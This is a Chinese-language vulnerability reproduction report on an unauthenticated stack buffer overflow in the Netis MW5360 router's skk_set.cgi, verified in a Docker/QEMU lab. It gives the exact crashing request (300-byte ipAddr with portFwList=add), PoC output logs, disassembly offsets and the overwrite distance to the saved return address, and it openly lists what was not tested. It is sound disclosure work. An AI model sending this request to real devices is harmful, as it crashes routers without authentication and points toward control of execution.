# VULN-mw5360-06-stkof-portfwcheck-ipaddr —— Netis MW5360 V1.0.1.7563 skk_set.cgi portFwList/ipAddr 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它），函数 `portfw_check`（0x418400）
- 类型：CWE-121 栈缓冲区溢出（未限长 `strcpy` / `strcat` 拼接 HTTP 表单值到 0x80 字节栈缓冲区）
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单 `portFwList=add` + `ipAddr` 为 300 字节
- 可观察现象（对照 → 触发）：
  - 对照：`ipAddr=1.2.3.4` → HTTP 200 `["SUCCESS"]`，`/var/log/boa.log` 无崩溃记录
  - 触发：`ipAddr` = 300 个 `'A'` → HTTP 200 且 **body 为空**（CGI 中途死掉），`/var/log/boa.log` 新增
    `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（二进制自带的 segv_handler 捕获到 SIGSEGV）；
    随后的 `skk_set.cgi` 请求返回 `["LOCK"]`（崩溃的 CGI 留下了 `/tmp/lock_all.lock`）
  - `boa` 进程本身仍存活（`GET /login.html` → 200），死掉的只是该次 CGI 子进程
- 证据（本目录）：
  - `evidence/VULN-mw5360-06-stkof-portfwcheck-ipaddr.pcap` —— 66 帧真实抓包（sha256 见 `evidence/SHA256SUMS`）
  - `poc/vuln-mw5360-06-stkof-portfwcheck-ipaddr.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证即可触发、单次稳定崩掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：这里只计“稳定崩溃”的 A:H；同一溢出可控到保存的 `$ra`（被 0x41414141 覆盖），
未进一步验证代码执行，故不按 C/I 计分也不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，请求前用 `skk_get.cgi` 的 `routerState` 确认
  `login_flag=0`（未登录态）。
- 不需要非默认配置：容器出厂 MIB 即可（`skk_set.cgi` 的 `flags=1` 表项在默认 MIB 下会被
  `IGD_GetCgiHandler` 放行；容器实测无 Cookie 进去 handler）。设置管理员口令之后的登录态未测。
- 触发只需两个表单字段：`portFwList=add`（或 `mod`）与超长 `ipAddr`；`proto`/`extPort`/`intPort`/
  `comment` 也在同一缓冲区后面拼接，但在 300 字节 `ipAddr` 时 `ipAddr` 本身已越界。
- 只影响该次请求的 CGI 子进程：`boa` 仍服务（`/login.html` 200），但 `/tmp/lock_all.lock`
  残留会让后续 skk_set 请求返回 `["LOCK"]`（直到 main 的计数到 3 后 `rm -rf /tmp/lock_all.lock`）。
- 未验证：真实设备上是否同样，以及该溢出能否变成可控执行流/RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现：按 tag `:1.0.1.7563` 取仓库名；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name <name> <镜像名>`，`docker port <name> 80/tcp` 得宿主端口
- 容器内观测（lab 特有）：需要 `docker exec <name> /hostbin/busybox sh -c "cat /var/log/boa.log"`
  读取 boa 日志里的 segv 记录；真实设备上这一条就是串口/日志里的同一行。PoC 通过
  `docker ps` 按端口反查容器名，属于 lab 辅助步，不代表真实设备需要它。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv，/tmp/lock_all.lock 不存在）
docker run -itdP --name mw5360_mem <镜像名>
PORT=$(docker port mw5360_mem 80/tcp | sed 's/.*://')
# 等健康检查 healthy / /login.html 200

# 2) 手动跑 PoC（可选先验证；跑完容器就处于崩溃后的 LOCK 态，需换新容器再跑）
python3 poc/vuln-mw5360-06-stkof-portfwcheck-ipaddr.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-06-stkof-portfwcheck-ipaddr.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-06-stkof-portfwcheck-ipaddr \
    --iface lo0 --capture-port $PORT --max-secs 30 --json

# 4) 写报告后，用同一 nonce 复跑（新容器）并回写 MANIFEST
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-06-stkof-portfwcheck-ipaddr.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-06-stkof-portfwcheck-ipaddr \
    --nonce <上一步 nonce> --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-06-stkof-portfwcheck-ipaddr.pcap`，66 帧，26.5 KB
- sha256：`f405841510b598edcd87c4bfb2ffb60bbe92cde647a8dde4ba3d8103a354f00b`
- 本次运行 nonce：`RV-4b78bbb2cbde696cf0996187`（PCAP 原始字节里可检索到，repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56227,http -Y http`）：
  - frame 5: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` → 200（对照：未登录 `login_flag=0`）
  - frame 29/30: `POST /cgi-bin/skk_set.cgi`（对照，短 `ipAddr=1.2.3.4`）→ 200，body `["SUCCESS"]`
  - frame 43/44: `POST /cgi-bin/skk_set.cgi`（触发，`ipAddr`=300 个 `'A'`）→ 200，body **为空**
  - frame 57/58: `POST /cgi-bin/skk_set.cgi`（崩溃后）→ 200，body `["LOCK"]`
  - 均从 127.0.0.1 临时端口发往 127.0.0.1:56227

### 5.2 关键响应 / 日志

PoC 在抓包 run 的输出（同一次 REPRO_VERIFY 运行）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: ipAddr=1.2.3.4 -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: short ipAddr adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: ipAddr=300 bytes does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail= | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi portFwList=add ipAddr=<300 bytes> crashed netis.cgi: ...
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`；
`/tmp/lock_all.lock` 存在（权限 0640 nobody，0 字节）；`ps` 里 `netis.cgi` 子进程已消失、`boa` 仍在。

静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）：

- `skk_set`（0x419790）→ `loop_set`（0x4193b4）遍历 `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项
  `{char *name; int (*handler)(); ...}`）；第 22 项 `portFwList` 的 handler = 0x418400 `portfw_check`。
- `portfw_check` 栈帧 0x180：
  - 0x41841c–0x418430：`memset($fp+0x54, 0, 0x80)` —— 第一个 0x80 字节缓冲区
  - 0x418454–0x4184dc：`get_form_value(params,"ipAddr")` → **`strcpy($fp+0x54, value)`**（无长度检查）
  - 0x4184e4–0x418520：`proto` → `strcpy($fp+0x54+strlen, value)`
  - 0x418528–0x418564：`extPort` → 同上
  - 0x41856c–0x4185a8：`intPort` → 同上
  - 0x4185b0–0x418604：`comment` → `Base64decode` 到 `$fp+0x154` → 再 `strcpy($fp+0x54+strlen, decoded)`
  - 0x41883c `lw $ra, 0x17c($sp)` / 0x418848 `jr $ra`：函数返回；保存的 `$ra` 在 `$fp+0x17c`
- `0x17c - 0x54 = 0x128 = 296` 字节：`ipAddr` 到 300 字节就覆盖到保存的 `$ra`（以及 `$fp+0xd4`
  的第二个 0x80 缓冲区、`$fp+0x154` 的解码缓冲区和保存的 `$fp`）。
- 二进制自带 `segv_handler`（0x407190）捕获 SIGSEGV 后往 boa 日志打印
  `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，与实测日志一致。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 | `POST skk_set.cgi ... ipAddr=1.2.3.4` | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 触发 | `ipAddr`=300 个 `'A'` | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_set 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]` |
| 崩溃后状态 | 再发一次普通 skk_set | `["LOCK"]`（锁文件残留） | `["LOCK"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩 + 触发稳定 SIGSEGV（日志有 segv_handler 行）+ 崩溃后状态翻转」→ PASS
（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：溢出把保存的 `$ra` 覆盖为 `0x41414141`（`'A'*4`），足以稳定崩溃；但未构造
  可控跳转（需要知道栈/文本基址与可用 gadget，qemu-user 下栈地址随 ASLR 变）。“可控执行流”只
  到“可覆盖 `$ra` 的四字节”为止，未证实能执行任意代码，故 CVSS 只按 A:H 记 7.5。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上的栈布局、
  NX/ASLR 与是否有看门狗重启未测。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求；设置管理员口令后 `skk_set.cgi`
  是否仍无需登录未验证。
- **阈值未精确量化**：已测 100/200 字节不崩、300 字节崩；精确临界值未逐字节标定（静态距离
  `0x128 = 296` 减去紧随其后的 `proto/extPort/intPort/comment` 长度）。
- 其他同缓冲区字段（`proto`/`extPort`/`intPort`/`comment`）同样可溢出，未分别单独验证；
  `comment` 走 `Base64decode` 后经同一 `strcpy` 追加，长度受解码结果影响。
- 未确认该溢出是否有其他调用路径（`portFwList=mod` 分支等）也在同一缓冲区上。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-01-cmdinj-settools.md` 等（同 `skk_set.cgi` 分发链）
